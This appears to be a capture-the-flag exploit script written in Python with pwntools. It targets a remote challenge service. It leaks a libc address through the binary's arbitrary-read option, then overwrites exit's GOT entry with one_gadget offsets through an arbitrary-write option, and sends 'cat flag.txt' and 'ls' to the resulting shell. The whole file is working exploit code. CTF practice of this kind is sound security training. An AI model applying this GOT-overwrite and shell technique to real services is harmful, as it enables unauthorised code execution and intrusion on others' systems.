#!/usr/bin/env python3
from pwn import *

context.log_level = 'warn'

HOST = 'tcp.flagyard.com'
PORT = 25192

one_gadgets = [0x583ec, 0x583f3, 0xef4ce]

for og_offset in one_gadgets:
    try:
        io = remote(HOST, PORT)
        
        io.recvuntil(b'Reference: ')
        win_addr = int(io.recvline().strip(), 16)
        base = win_addr - 0x1f88
        puts_got = base + 0x5f90
        exit_got = base + 0x5fc8
        
        # Leak libc
        io.recvuntil(b'> ')
        io.sendline(b'1')
        io.recvuntil(b'Address:')
        io.sendline(str(puts_got).encode())
        io.recvuntil(b'Value: ')
        puts_addr = int(io.recvline().strip(), 16)
        
        libc_base = puts_addr - 0x87be0
        one_gadget = libc_base + og_offset
        
        print(f"\n[*] Trying one_gadget @ {hex(og_offset)}")
        
        # Overwrite exit
        io.recvuntil(b'> ')
        io.sendline(b'2')
        io.recvuntil(b'Address:')
        io.sendline(str(exit_got).encode())
        io.recvuntil(b'Value:')
        io.sendline(str(one_gadget).encode())
        
        # Trigger
        io.sendline(b'3')
        io.sendline(b'cat flag.txt')
        io.sendline(b'cat /flag*')
        io.sendline(b'ls')
        
        data = io.recvall(timeout=3)
        if b'FlagY' in data or b'flag' in data:
            print(data.decode(errors='ignore'))
            break
        else:
            print(f"    No flag output")
        
        io.close()
    except:
        pass
